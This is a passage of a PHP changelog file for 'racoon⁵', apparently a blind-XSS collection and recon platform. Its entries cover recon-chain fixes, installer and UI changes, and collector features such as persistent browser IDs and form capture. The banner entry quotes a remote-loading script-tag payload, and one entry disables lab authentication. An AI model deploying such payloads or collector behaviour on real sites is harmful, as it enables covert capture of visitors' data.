<?php
declare(strict_types=1);

/**
 * Catatan perubahan yang tampil di halaman Tools.
 *
 * Aturan main proyek: setiap perbaikan bug yang ditemukan wajib
 * ditambahkan satu entri di daftar ini (terbaru di atas), supaya
 * halaman Tools selalu mencerminkan kondisi ekosistem terkini.
 *
 * Format entri:
 *   [
 *     'date'  => 'YYYY-MM-DD',
 *     'tag'   => 'lane' | 'tray' | 'dns' | 'purge' | 'unit' | 'ui' | 'fix',
 *     'title' => ['id' => '...', 'en' => '...'],
 *     'body'  => ['id' => '...', 'en' => '...'],
 *   ]
 */
return [
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Recon skyX: port target, crawler, analisis JS arsip, dan screenshot snap',
            'en' => 'skyX recon: target port, crawler, archived JS analysis, and snap screenshots',
        ],
        'body' => [
            'id' => 'Empat bug rantai recon diperbaiki. (1) Port non-standar target hilang karena httpx hanya memprobe hostname: origin target (skema+port) kini diuji langsung dan URL live host mempertahankan port, dipakai juga oleh seeds katana dan nuclei. (2) Katana hanya merangkak https://domain tanpa port: sekarang merangkak semua live host. (3) File JS dari arsip Wayback tidak pernah dianalisis: js_files kini gabungan hasil crawl dan arsip, dan blok analisis diekstrak ke analyze_js_files() (dengan catatan routes/secrets); tanpa file JS langkah ditandai done kosong, bukan failed. (4) Screenshot gowitness gagal di host karena snap chromium menulis ke /tmp privatnya: screenshot ditulis ke staging di HOME lalu dipindah (helper _chromium_screenshot). Angka waymore tidak lagi tertimpa jumlah deleted: count tetap jumlah arsip, note memuat verified_deleted. Uji: recon end-to-end terhadap server fixture lokal bersaksi hosts http://127.0.0.1:8099 (port utuh), crawl 3 URL, jsluice routes=3 secrets=1 (api_key dari app.js), dan screenshot PNG tertulis.',
            'en' => 'Four recon-chain bugs fixed. (1) The target non-standard port was lost because httpx only probes the hostname: the target origin (scheme+port) is now probed directly and the live host URL keeps the port, also used by katana seeds and nuclei. (2) Katana only crawled https://domain without port: it now crawls every live host. (3) JS files from the Wayback archive were never analyzed: js_files is now the union of crawled and archived results, and the analysis block was extracted into analyze_js_files() (with a routes/secrets note); with no JS files the step is marked done empty instead of failed. (4) gowitness screenshots failed on the host because snap chromium writes into its private /tmp: the screenshot is written to a staging dir in HOME then moved (helper _chromium_screenshot). The waymore number is no longer overwritten by the deleted count: count stays the archived total, the note carries verified_deleted. Test: end-to-end recon against a local fixture server shows hosts http://127.0.0.1:8099 (port preserved), 3 crawled URLs, jsluice routes=3 secrets=1 (api_key from app.js), and a written PNG screenshot.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'ui',
        'title' => [
            'id' => 'Header halaman engine skyX memakai ASCII art racoon',
            'en' => 'skyX engine page header uses the racoon ASCII art',
        ],
        'body' => [
            'id' => 'Logo gambar di kepala halaman engine skyX diganti ASCII art racoon (kepala braille, wordmark blok, baris repo dan kredit). Halaman tugas tetap memakai logo kecil supaya konten tidak terdorong ke bawah.',
            'en' => 'The image logo in the skyX engine page header is replaced with the racoon ASCII art (braille head, block wordmark, repo and credit lines). Job pages keep the small logo so content is not pushed down.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'unit',
        'title' => [
            'id' => 'Wizard installer satu sesi: mode, tunnel Cloudflare, dan admin',
            'en' => 'Single-session installer wizard: mode, Cloudflare tunnel, and admin',
        ],
        'body' => [
            'id' => 'install.py --wizard memandu satu sesi: pilih mode [1] lokal / [2] via Cloudflare Tunnel Kamu, domain, token Cloudflare (tersembunyi), username admin, dan sandi (tersembunyi + konfirmasi). Mode publik memakai deploy/setup_tunnel.py untuk memvalidasi token, mencari zone, membuat atau memakai ulang tunnel "racoon" di akun pengguna (config_src cloudflare), menerapkan ingress collector-only ke blind:18081 dengan catch-all 404 (config lama di-backup ke racoon-data), dan upsert CNAME proxied ke <tunnel-id>.cfargotunnel.com. Tunnel lama yang masih locally managed terdeteksi dan wizard memperingatkan untuk menghentikan unit cloudflared lama. TUNNEL_TOKEN ditulis ke .env (0600, key lain dipertahankan), stack dijalankan dengan profil tunnel, admin dibuat lewat stdin (bukan argv), lalu dashboard dan probe publik diverifikasi. Perintah cloudflared di compose diperbaiki menjadi "tunnel run --token".',
            'en' => 'install.py --wizard guides one session: pick mode [1] local / [2] via Cloudflare Tunnel Kamu, domain, Cloudflare token (hidden), admin username, and password (hidden + confirm). Public mode uses deploy/setup_tunnel.py to verify the token, find the zone, create or reuse the "racoon" tunnel in the user account (config_src cloudflare), apply collector-only ingress to blind:18081 with a 404 catch-all (old config backed up to racoon-data), and upsert a proxied CNAME to <tunnel-id>.cfargotunnel.com. An existing locally-managed tunnel is detected and the wizard warns to stop the old cloudflared unit. TUNNEL_TOKEN is written to .env (0600, other keys preserved), the stack starts with the tunnel profile, the admin is created via stdin (not argv), then the dashboard and public probes are verified. The compose cloudflared command is fixed to "tunnel run --token".',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'ui',
        'title' => [
            'id' => 'Banner installer racoon diganti ASCII art racoon yang rapi',
            'en' => 'racoon installer banner replaced with a clean racoon ASCII art',
        ],
        'body' => [
            'id' => 'Banner install.py tidak lagi memakai baris "◢◤ racoon⁵ Stable" + garis pemisah. Kini tampil kepala racoon braille, wordmark blok "racoon" yang disejajarkan ulang (art 666 sebelumnya tidak rata), lalu baris Racoon⁵ © 2026, <script src=//x🅍.s >_, iamsky - Made with 🖤️, dan garis penutup. Dua baris pertama juga menambahkan // racoon⁵ dan tautan repo.',
            'en' => 'The install.py banner no longer uses the "◢◤ racoon⁵ Stable" line + separator. It now shows the braille racoon head, a re-aligned block "racoon" wordmark (the earlier 666 art was misaligned), then Racoon⁵ © 2026, <script src=//x🅍.s >_, iamsky - Made with 🖤️, and a closing line. The first two lines also add // racoon⁵ and the repo URL.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Halaman tugas skyX mandiri: hasil job tidak lagi menumpang di halaman engine',
            'en' => 'skyX job detail is a standalone page: results no longer sit under the engine form',
        ],
        'body' => [
            'id' => 'Tautan Detail tugas dan redirect setelah submit/cancel tidak lagi menambahkan &modal=1. Saat URL berisi ?job= tanpa modal, skyx.php hanya merender bagian tugas (kartu job, laporan recon, analisis JS, terminal) beserta tautan kembali ke engine; form engine dan tabel Tugas terakhir disembunyikan. Penyebab hasil bocor di halaman engine adalah detail job dirender inline di bawah form sebagai modal opsional. Tampilan modal lama tetap didukung untuk tautan lama.',
            'en' => 'Job Detail links and the redirect after submit/cancel no longer append &modal=1. When the URL has ?job= without modal, skyx.php renders only the job part (job card, recon report, JS analysis, terminal) plus a back link to the engine; the engine form and Recent Jobs table are hidden. The reason results leaked onto the engine page was that job detail rendered inline under the form as an optional modal. The old modal view still works for legacy links.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'ui',
        'title' => [
            'id' => 'Analisis JavaScript skyX: daftar file jadi sidebar yang terbaca',
            'en' => 'skyX JavaScript analysis: the file list becomes a readable sidebar',
        ],
        'body' => [
            'id' => 'Daftar hasil JS yang sebelumnya deretan tautan acak kini dua kolom: sidebar kiri berisi tiap file dengan jumlah route dan secret, panel kanan menampilkan detail file terpilih. Tautan tiap item mempertahankan konteks halaman tugas (skyx?job=<id>&js=<n>#js-analysis), jadi klik tidak melempar user ke halaman lain. Layout turun menjadi satu kolom di layar sempit.',
            'en' => 'The JS result list that used to be a row of loose links is now two columns: the left sidebar lists each file with its route and secret counts, the right panel shows the selected file detail. Each item link keeps the job page context (skyx?job=<id>&js=<n>#js-analysis), so a click no longer throws the user onto another page. The layout collapses to one column on narrow screens.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Terminal skyX: status nyata dari server dan poll yang benar-benar berjalan',
            'en' => 'skyX terminal: real server status and polling that actually runs',
        ],
        'body' => [
            'id' => 'Akar masalah terminal yang selalu Menunggu output... ternyata IIFE skrip job ditutup dengan }); alih-alih })(); sehingga seluruh polling tidak pernah dijalankan; selain itu ada dua setInterval(pollJobNotifications, 3000) ganda, fetch ke /skyx_stream.php?job=new, dan pesan data.phase yang mengacaukan status. Perbaikan: IIFE dipanggil, kode notifikasi ganda dihapus, label dan pill diinisialisasi dari status job di server (job selesai langsung menampilkan selesai/gagal, bukan Langsung), placeholder dihapus saat baris pertama masuk, job selesai tanpa log (HTTP 404) menampilkan status final lalu berhenti tanpa pesan Gagal membaca aliran, dan metrik elapsed/throughput ikut dirender. Kunci i18n skyx.stream_no_output ditambah ID+EN.',
            'en' => 'The root cause of the terminal that always showed Menunggu output... was the job script IIFE closing with }); instead of })(); so all polling never ran; on top of that there were two duplicate setInterval(pollJobNotifications, 3000) calls, a fetch to /skyx_stream.php?job=new, and a data.phase message that confused the status. Fixes: the IIFE is invoked, the duplicate notification code is removed, label and pill initialize from the server job status (a finished job shows done/failed immediately, not Live), the placeholder is removed when the first line arrives, a finished job without a log (HTTP 404) shows the final status and stops without a Failed to read stream message, and elapsed/throughput metrics are rendered too. The i18n key skyx.stream_no_output was added in ID+EN.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'CVE-2026-32746: target host/IP polos dan port telnet dapat dipilih',
            'en' => 'CVE-2026-32746: bare host/IP targets and a selectable telnet port',
        ],
        'body' => [
            'id' => 'Form CVE sebelumnya memakai validasi target http(s) sehingga host telnet polos ditolak, dan port selalu 23. Sekarang target boleh host/IP polos, host:port, telnet://host:port, atau URL; field Port telnet (1-65535) ditambahkan dan divalidasi, worker memakainya dan tetap menghormati host:port pada job lama tanpa field itu. Halaman tugas menampilkan verdict, host:port, hasil baseline/probe, serta hint arti verdict dari laporan JSON. Hint modul diperbarui ID+EN.',
            'en' => 'The CVE form previously used http(s) target validation so a bare telnet host was rejected, and the port was always 23. Now the target can be a bare host/IP, host:port, telnet://host:port, or a URL; a Telnet port field (1-65535) was added and validated, the worker uses it and still honors host:port on old jobs without the field. The job page shows the verdict, host:port, baseline/probe outcomes, and a hint explaining the verdict from the JSON report. The module hint was updated in ID+EN.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Nettacker kembali muncul di skyX: admin buatan init.php kini punya role=admin',
            'en' => 'Nettacker is back in skyX: admins created by init.php now carry role=admin',
        ],
        'body' => [
            'id' => 'is_admin() hanya melihat field role di users.json, sedangkan bin/init.php membuat user admin tanpa role, sehingga opsi Nettacker (dan fitur admin-only lain) disembunyikan walau user bernama admin. init.php sekarang menulis role=admin saat membuat user dan menambal role yang hilang saat reset sandi; user admin yang ada di instalasi ini sudah ditambal dan is_admin terbukti true. Otorisasi Nettacker tetap admin-only, bukan dibuka untuk semua user.',
            'en' => 'is_admin() only looks at the role field in users.json, while bin/init.php created the admin user without a role, so the Nettacker option (and other admin-only features) were hidden even for a user named admin. init.php now writes role=admin on create and backfills a missing role on password reset; the existing admin user in this installation was patched and is_admin was proven true. Nettacker authorization stays admin-only, it is not opened to every user.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Image racoon membawa ffuf, chromium, nuclei, dan gowitness untuk recon skyX',
            'en' => 'The racoon image ships ffuf, chromium, nuclei, and gowitness for skyX recon',
        ],
        'body' => [
            'id' => 'Recon di dalam container selalu gagal di ffuf (belum terinstal), nuclei (missing), dan gowitness (chromium tidak ditemukan) walau host punya binernya, karena worker berjalan di image yang hanya berisi PHP. Dockerfile kini memasang ffuf dan chromium dari apt serta nuclei dan gowitness dari rilis resmi GitHub (arsitektur mengikuti TARGETARCH). docker-compose.yml memberi HOME yang bisa ditulis www-data agar nuclei dapat menyimpan template/konfigurasi di volume data, dan Dockerfile menghapus baris unset HOME di /etc/apache2/envvars yang selama ini membuang variabel itu sebelum Apache start. Worker mengambil screenshot dengan chromium headless lebih dulu (terbukti andal), lalu mencoba gowitness v3 (scan file -s <dir> --chrome-path chromium) bila belum ada hasil; dengan chromium 156 gowitness memang gagal mengambil screenshot (context deadline exceeded) walau navigasi sukses, jadi jalur chromium yang dipakai. Catatan: ukuran image bertambah karena paket chromium.',
            'en' => 'Recon inside the container always failed at ffuf (not installed), nuclei (missing), and gowitness (chromium not found) even though the host has the binaries, because the worker runs in a PHP-only image. The Dockerfile now installs ffuf and chromium from apt plus nuclei and gowitness from official GitHub releases (architecture follows TARGETARCH). docker-compose.yml provides a HOME writable by www-data so nuclei can keep templates/config in the data volume, and the Dockerfile removes the unset HOME line in /etc/apache2/envvars that used to drop the variable before Apache starts. The worker takes screenshots with headless chromium first (proven reliable), then tries gowitness v3 (scan file -s <dir> --chrome-path chromium) when there is no result yet; with chromium 156 gowitness does fail to grab screenshots (context deadline exceeded) even though navigation succeeds, so the chromium path is the one used. Note: the image size grows because of the chromium packages.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Login 500 setelah init admin: users.json milik root, bukan www-data',
            'en' => 'Login 500 after admin init: users.json owned by root instead of www-data',
        ],
        'body' => [
            'id' => 'Membuat admin dengan docker compose exec (tanpa -u) berjalan sebagai root, sehingga racoon-data/users.json dan users.json.lock jadi milik root:root 0644. Apache/PHP berjalan sebagai www-data, jadi setiap POST login gagal 500 (fopen lock: Permission denied di lib/store.php) meskipun password benar. Perbaikan: bin/init.php kini meng-chown users.json dan users.json.lock ke www-data bila dijalankan sebagai root, dan perintah di install.py memakai docker compose exec -u www-data. Runtime instalasi ini sudah di-chown manual dan login terbukti 302 -> /dashboard 200.',
            'en' => 'Creating an admin with docker compose exec (without -u) ran as root, so racoon-data/users.json and users.json.lock ended up owned by root:root 0644. Apache/PHP runs as www-data, so every login POST failed with 500 (fopen lock: Permission denied in lib/store.php) even with the correct password. Fix: bin/init.php now chowns users.json and users.json.lock to www-data when run as root, and install.py commands use docker compose exec -u www-data. This installation was chowned manually and login was verified 302 -> /dashboard 200.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Install --local: service blind & waf bisa start (SKYPROXY_LAB_ALLOW_NO_AUTH=1 di docker-compose.yml)',
            'en' => 'Local install: blind & waf services can start (SKYPROXY_LAB_ALLOW_NO_AUTH=1 set in docker-compose.yml)',
        ],
        'body' => [
            'id' => 'Saat install --local (domain racoon.local, ports 8080/8443/18082) container blind dan waf crash-loop karena skyProxy_racoon.json dan skyProxy-waf.json tidak punya auth; skyproxy_lab.cmd_serve_local menolak start bila basic auth kosong dan SKYPROXY_LAB_ALLOW_NO_AUTH != 1. Sekarang docker-compose.yml me-set SKYPROXY_LAB_ALLOW_NO_AUTH=1 untuk service blind dan waf (pola sama dengan SKYPROXY_ALLOW_INSECURE_BIND untuk lab internal di container). Admin pertama dibuat manual via docker compose exec racoon php bin/init.php admin (tidak ada default). Payload default racoon tetap di-seed oleh docker-entrypoint.sh.',
            'en' => 'During local install (domain racoon.local, ports 8080/8443/18082) the blind and waf containers crash-looped because skyProxy_racoon.json and skyProxy-waf.json have no auth; skyproxy_lab.cmd_serve_local refuses to start without basic auth unless SKYPROXY_LAB_ALLOW_NO_AUTH=1. docker-compose.yml now sets SKYPROXY_LAB_ALLOW_NO_AUTH=1 for both the blind and waf services (same pattern as SKYPROXY_ALLOW_INSECURE_BIND for lab internal in container). The first admin was created manually via docker compose exec racoon php bin/init.php admin (no default exists). The default payload racoon is still seeded by docker-entrypoint.sh.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'purge',
        'title' => [
            'id' => 'Bersih-bersih struktur repo: hapus __pycache__, _quarantine, attic, skills-lock.json',
            'en' => 'Repo structure cleanup: remove __pycache__, _quarantine, attic, skills-lock.json',
        ],
        'body' => [
            'id' => 'Audit struktur repo menemukan sisa __pycache__/ (bytecode regen), _quarantine/ (hanya .bak lama), attic/ (salinan spike yang sempat dipindah), dan skills-lock.json (lock skill repos dari .agents/.claude). Semua sudah diarsip ke /tmp/opencode/racoon-backup sebelum hapus; .gitignore disesuaikan (baris spike/, _quarantine/, skills-lock.json, attic/ dihapus). Yang lain disimpan: core app root, backend Python, modul lib/bin/assets/collector/ops/deploy/tests/tools/docs/plugins-src/nexus/replica/skyx-tools, .agents/.claude (direferensikan skyx_worker.py sebagai lokasi skill), config contoh, dan racoon-data/.',
            'en' => 'Audit of repo structure found leftovers: __pycache__/ (regenerated bytecode), _quarantine/ (only old .bak files), attic/ (copy of the spike that was moved earlier), and skills-lock.json (lock of skill repos from .agents/.claude). All were archived to /tmp/opencode/racoon-backup before removal; .gitignore was updated (removed lines spike/, _quarantine/, skills-lock.json, attic/). Everything else is kept: root core app, Python backend, modules (lib, bin, assets, collector, ops, deploy, tests, tools, docs, plugins-src, nexus, replica, skyx-tools), .agents/.claude (referenced by skyx_worker.py as skill location), example configs, and racoon-data/.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'racoonwanWAF telemetry: hapus domain hardcoded, pakai host instalasi nyata',
            'en' => 'racoonwanWAF telemetry: remove hardcoded domains, use real installation hosts',
        ],
        'body' => [
            'id' => 'Tab Telemetry WAF sebelumnya mem-probe dan menampilkan daftar domain hardcoded milik instalasi lain (hybrid/express/domainkamu/racoon/waf.domainkamu.com) serta lookup zona Cloudflare hardcoded ke domainkamu.com, sehingga data tampak salah/palsu untuk instalasi self-host. Sekarang host probe/Cloudflare diambil dari konfigurasi instalasi ini: APP_URL, situs WAF yang terdaftar (wafc_load_sites), dan host request saat ini (localhost dikecualikan). Zona CF bisa diset via CF_ZONE_ID/CF_ZONE_NAME (env atau ~/.config/cloudflare/racoon-api.env); jika zone id kosong, nama zona diturunkan dari host terkonfigurasi, bukan hardcoded. Tidak ada data demo yang disuntikkan.',
            'en' => 'The WAF Telemetry tab previously probed and displayed a hardcoded domain list from another installation (hybrid/express/domainkamu/racoon/waf.domainkamu.com) and hardcoded the Cloudflare zone lookup to domainkamu.com, making the data wrong/fake for self-hosted installs. Probe/Cloudflare hosts now come from this installation config: APP_URL, registered WAF sites (wafc_load_sites), and the current request host (localhost excluded). CF zone can be set via CF_ZONE_ID/CF_ZONE_NAME (env or ~/.config/cloudflare/racoon-api.env); when zone id is empty the zone name is derived from the configured host, not hardcoded. No demo data is injected.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'fix',
        'title' => [
            'id' => 'Collector persistent: BID stabil lintas reload (paritas payload_racoon)',
            'en' => 'Persistent collector: stable BID across reloads (payload_racoon parity)',
        ],
        'body' => [
            'id' => 'Perbandingan dengan /run/media/evilsky/Data Skyy/payload_racoon (acuan) menunjukkan gap persistensi/akurasi. Di collector/rac-collector.src.js (source of truth) di-port: (1) BID stabil lintas reload saat CONFIG.persistent aktif (localStorage racoon_bid_<pid>, mode non-persistent tetap acak); (2) console.rac ring buffer + extra.console/extra.clientid saat persistent; (3) re-capture aman pada navigasi SPA (pushState/replaceState/popstate/hashchange) dan submit form (trigger form/spa, tanpa screenshot ulang, tanpa DOM rewrite invasif); (4) shortboost homoglyph client-side (map+normalize+URL helper, opt-in transport via window.__RAC_SHORTBOOST_TRANSPORT__) untuk parity payload_racoon. Collector dibangun ulang via ops/build-collector.php. File payload_racoon tidak disalin mentah karena arsitekturnya modular dan akan mematahkan placeholder __RAC_*_JSON__/build racoon; porting disesuaikan ke kontrak racoon.',
            'en' => 'Comparison with /run/media/evilsky/Data Skyy/payload_racoon (reference) showed persistence/accuracy gaps. Ported into collector/rac-collector.src.js (source of truth): (1) stable BID across reloads when CONFIG.persistent is on (localStorage racoon_bid_<pid>, non-persistent stays random); (2) console.rac ring buffer + extra.console/extra.clientid when persistent; (3) safe re-capture on SPA navigation (pushState/replaceState/popstate/hashchange) and form submit (form/spa trigger, no repeated screenshot, no invasive DOM rewrite); (4) client-side shortboost homoglyph (map+normalize+URL helper, opt-in transport via window.__RAC_SHORTBOOST_TRANSPORT__) for payload_racoon parity. Collector rebuilt via ops/build-collector.php. Raw payload_racoon files were not copied because their modular architecture would break racoon __RAC_*_JSON__ placeholders/build; behavior was adapted to racoon contract.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'ui',
        'title' => [
            'id' => 'Tata letak baris aksi report: tombol kiri bawah ikon, pil posisi kanan ujung',
            'en' => 'Report action row layout: buttons left under icon, position pill at right end',
        ],
        'body' => [
            'id' => 'Sesuai klarifikasi: tombol aksi (Hapus laporan, Arsipkan, Bagikan laporan) dikembalikan ke sisi kiri di bawah ikon/judul REPORT #n, sedangkan pil posisi (mis. "Report #34 dari 33") berada di ujung kanan pada baris yang sama. Satu baris .report-actions memakai justify-content:space-between + align-items:center; grup tombol dibungkus container flex kiri. Ikon racoon tetap di samping kiri teks REPORT #n (di dalam h1.report-seq-title, terverifikasi di RaCoon/Dracula/Ares/ezXSS.ui). Nav terpisah di atas dihapus. Tidak ada perubahan perilaku aksi.',
            'en' => 'Per clarification: action buttons (Delete report, Archive, Share report) are back on the left under the REPORT #n icon/title, while the position pill (e.g. "Report #34 of 33") sits at the far right on the same row. One .report-actions row uses justify-content:space-between + align-items:center; buttons are wrapped in a left flex container. The racoon icon remains left of the REPORT #n text (inside h1.report-seq-title, verified in RaCoon/Dracula/Ares/ezXSS.ui). The separate top nav was removed. No action behavior changed.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'ui',
        'title' => [
            'id' => 'Teks keterangan yang berlebihan dihapus dari halaman Catatan, Alert, dan Admin',
            'en' => 'Redundant helper text removed from the Notes, Alerts, and Admin pages',
        ],
        'body' => [
            'id' => 'Atas permintaan, tiga halaman dibersihkan dari teks yang hanya mengulang fungsi UI. Catatan: subjudul "Catatan dan ASCII art milikmu." dihapus dari page-head; tombol catatan baru tetap ada dan didorong ke kanan dengan margin-left auto agar posisinya seperti halaman lain. Alert: seluruh page-head dihapus (subjudul "Kirim notifikasi otomatis saat ada laporan baru." dan tombol "Dasbor" yang mengarah ke index.php), dan baris "Kosongkan untuk mempertahankan nilai lama." dihapus dari alerts-foot sehingga tinggal tombol Simpan dan Uji. Admin: subjudul "Pengaturan global racoon⁵." dihapus, begitu pula judul kartu "Killswitch koleksi" dan status "MATI: koleksi normal" / "AKTIF: beacon tidak menyimpan laporan baru"; tombol killswitch tetap ada dan labelnya tetap menyampaikan status aktif/nonaktif. Semua ini perubahan markup PHP sehingga tampil identik di keempat tema (RaCoon, Dracula, Ares, ezXSS.ui) tanpa aturan CSS per tema; kunci i18n dibiarkan di kamus (tidak dipakai lagi) agar paritas ID/EN tidak berubah. Uji: php -l bersih pada notes.php, alerts.php, admin.php; grep memastikan teks-teks itu tidak lagi dirender dari ketiga halaman.',
            'en' => 'On request, three pages were cleaned of text that only repeated UI function. Notes: the "Your notes and ASCII art." subtitle is gone from the page-head; the new-note button remains and is pushed right with margin-left auto so it sits like on other pages. Alerts: the whole page-head is removed (the "Get notified automatically when a new report arrives." subtitle and the "Dashboard" button pointing at index.php), and the "Leave blank to keep the existing value." line is gone from alerts-foot, leaving just Save and Test. Admin: the "Global racoon⁵ settings." subtitle is removed, along with the "Collection killswitch" card heading and the "OFF: normal collection" / "ACTIVE: beacon will not store new reports" status; the killswitch button stays and its label still conveys the active/inactive state. These are PHP markup changes, so they render identically in all four themes (RaCoon, Dracula, Ares, ezXSS.ui) with no per-theme CSS; the i18n keys are left in the dictionaries (now unused) so ID/EN parity is unchanged. Test: php -l is clean on notes.php, alerts.php, admin.php; grep confirms those texts are no longer rendered from the three pages.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'ui',
        'title' => [
            'id' => 'Kartu 2FA dipindah ke bawah kartu Akun di halaman Pengaturan',
            'en' => '2FA card moved below the Account card on the Settings page',
        ],
        'body' => [
            'id' => 'Tata letak Pengaturan kini dua kolom: kolom kiri berisi kartu Foto profil + Nama tampil, kolom kanan berisi Akun lalu Autentikasi dua faktor (2FA) tepat di bawahnya. Sebelumnya grid dua kolom menaruh 2FA di baris kedua kolom kiri, di bawah Foto profil. Kolom kanan dibungkus wadah .settings-col (flex kolom, gap 16px, min-width 0) sehingga kedua kartu menumpuk rapat; di layar sempit grid tetap satu kolom dengan urutan Foto profil, Akun, 2FA. Anchor #2fa dan seluruh alur form 2FA tidak berubah. Uji: posisi kartu diukur di Chromium headless pada 1440px dan 390px untuk empat tema (RaCoon, Dracula, Ares, ezXSS.ui): 2FA selalu tepat di bawah Akun (kolom kanan, top 342 vs Akun 172 di desktop; 914 vs 683 di mobile), tanpa gulir horizontal, dan screenshot keempat tema tampil sesuai paletnya.',
            'en' => 'The Settings layout is now two columns: the left column holds the Profile photo + Display name card, the right column holds Account followed directly by Two-factor authentication (2FA). Previously the two-column grid placed 2FA in row two of the left column, under Profile photo. The right column is wrapped in a .settings-col container (flex column, 16px gap, min-width 0) so both cards stack tightly; on narrow screens the grid stays single-column in the order Profile photo, Account, 2FA. The #2fa anchor and every 2FA form flow are unchanged. Test: card positions were measured in headless Chromium at 1440px and 390px for four themes (RaCoon, Dracula, Ares, ezXSS.ui): 2FA is always directly below Account (right column, top 342 vs Account 172 on desktop; 914 vs 683 on mobile), with no horizontal scroll, and the four-theme screenshots match each palette.',
        ],
    ],
    [
        'date' => '2026-12-18',
        'tag' => 'ui',
        'title' => [
            'id' => 'Audit responsif mobile: enam halaman tidak lagi terpotong di layar ponsel',
            'en' => 'Mobile responsive audit: six pages no longer cut off on phones',
        ],
        'body' => [
            'id' => 'Audit responsif menyeluruh pada lebar 390px: semua tab dashboard, grup Lab (Proxy, Alur, Nexus, Plugin, skyX, Tools), halaman pengaturan/alert/API/admin/audit/profil/catatan, konsol WAF, dan state menu (profil, tema, Lab, perintah) dipotret lintas empat tema (RaCoon, Dracula, Ares, ezXSS.ui) memakai Chromium headless lewat CDP. Sebelum perbaikan, enam halaman menggulir horizontal: skyx (723px), tools (886px), admin (468px), audit (1253px), serta waf dan racoonwan (678px, 742px di ezXSS.ui); pada tema ezXSS.ui overflow malah disembunyikan sehingga konten terpotong. Perbaikan: grid skyX memakai minmax(0,1fr) dengan kartu min-width 0 dan tabel skyx yang bisa digulir; entri changelog Tools memakai minmax(0,1fr) plus overflow-wrap; konsol WAF memakai grid minmax(0,1fr), sidebar min-width 0, nav yang bisa digulir, dan tabel tanpa wrap yang digulir; tabel audit dan tabel pengguna admin mendapat gulir horizontal; blok pre kini bisa digulir. Versi aset dinaikkan (app.css v7, waf-console-v2 v4, tools-eco v2). Uji: setelah perbaikan 0 h-scroll dan 0 temuan non-skip-link di seluruh halaman × 4 tema; desktop 1440px tidak berubah dan tanpa h-scroll di waf, audit, admin, tools, skyx, dan dashboard.',
            'en' => 'Full responsive audit at 390px width: every dashboard tab, the Lab group (Proxy, Flows, Nexus, Plugins, skyX, Tools), settings/alerts/API/admin/audit/profile/notes pages, the WAF console, and menu states (profile, theme, Lab, command) were captured across four themes (RaCoon, Dracula, Ares, ezXSS.ui) using headless Chromium over CDP. Before the fix six pages scrolled horizontally: skyx (723px), tools (886px), admin (468px), audit (1253px), and waf/racoonwan (678px, 742px under ezXSS.ui); under ezXSS.ui the overflow was hidden instead, cutting content off. Fixes: the skyX grid uses minmax(0,1fr) with min-width 0 cards and a scrollable skyx table; Tools changelog entries use minmax(0,1fr) plus overflow-wrap; the WAF console uses a minmax(0,1fr) grid, a min-width 0 sidebar, a scrollable nav, and non-wrapping scrollable WAF tables; the audit and admin user tables scroll horizontally; pre blocks can now scroll. Asset versions were bumped (app.css v7, waf-console-v2 v4, tools-eco v2). Test: after the fix, 0 h-scroll and 0 non-skip-link findings across all pages × 4 themes; the 1440px desktop layout is unchanged and has no h-scroll on waf, audit, admin, tools, skyx, or dashboard.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'security',
        'title' => [
            'id' => 'Login throttle kini scope user, IP, dan global',
            'en' => 'Login throttle now covers user, IP, and global scopes',
        ],
        'body' => [
            'id' => 'Pembatasan login sebelumnya hanya per IP+username (10/15 menit). Kini ada scope user (10/15 menit), scope IP (30/15 menit), dan scope global (200/15 menit) di .login_throttle.json. Login berhasil membersihkan scope user; kegagalan menambah ketiga scope. Admin juga kini memakai role eksplisit, bukan fallback nama pengguna admin; akun admin lama sudah diberi role admin.',
            'en' => 'Login throttling previously only limited IP+username (10 attempts / 15 minutes). It now has user (10/15m), IP (30/15m), and global (200/15m) scopes in .login_throttle.json. Successful login clears the user scope; failures add to all three. Admin authorization now uses the explicit role instead of a username=admin fallback; the legacy admin account was given the admin role.',
        ],
    ],
    [
        'date' => '2026-12-16',
        'tag' => 'security',
        'title' => [
            'id' => 'Kredensial lab skyProxy dipindah ke env',
            'en' => 'skyProxy lab credential moved to environment',
        ],
        'body' => [
            'id' => 'password auth di skyProxy-lab.local.json dan backup quarantine dihapus; proses lab kini meminta prUser/prPassword dari environment dan menolak start tanpa auth kecuali SKYPROXY_LAB_ALLOW_NO_AUTH=1 untuk lab lokal terpercaya. Instruksi restart di SKYPROXY-PUBLIC-STEPS.txt diperbarui agar ambil kredensial dari secret manager. Kredensial lama dianggap rotasi.',
            'en' => 'The auth.password value in skyProxy-lab.local.json and its quarantine backups were removed. The lab server now requires prUser/prPassword from the environment and refuses to start without auth unless SKYPROXY_LAB_ALLOW_NO_AUTH=1 for a trusted local lab. Restart instructions in SKYPROXY-PUBLIC-STEPS.txt now pull credentials from a secret manager. The old credential is considered rotated.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'security',
        'title' => [
            'id' => 'Gerbang login mengikuti pola ezXSS di /manage',
            'en' => 'Login gate now follows the ezXSS /manage pattern',
        ],
        'body' => [
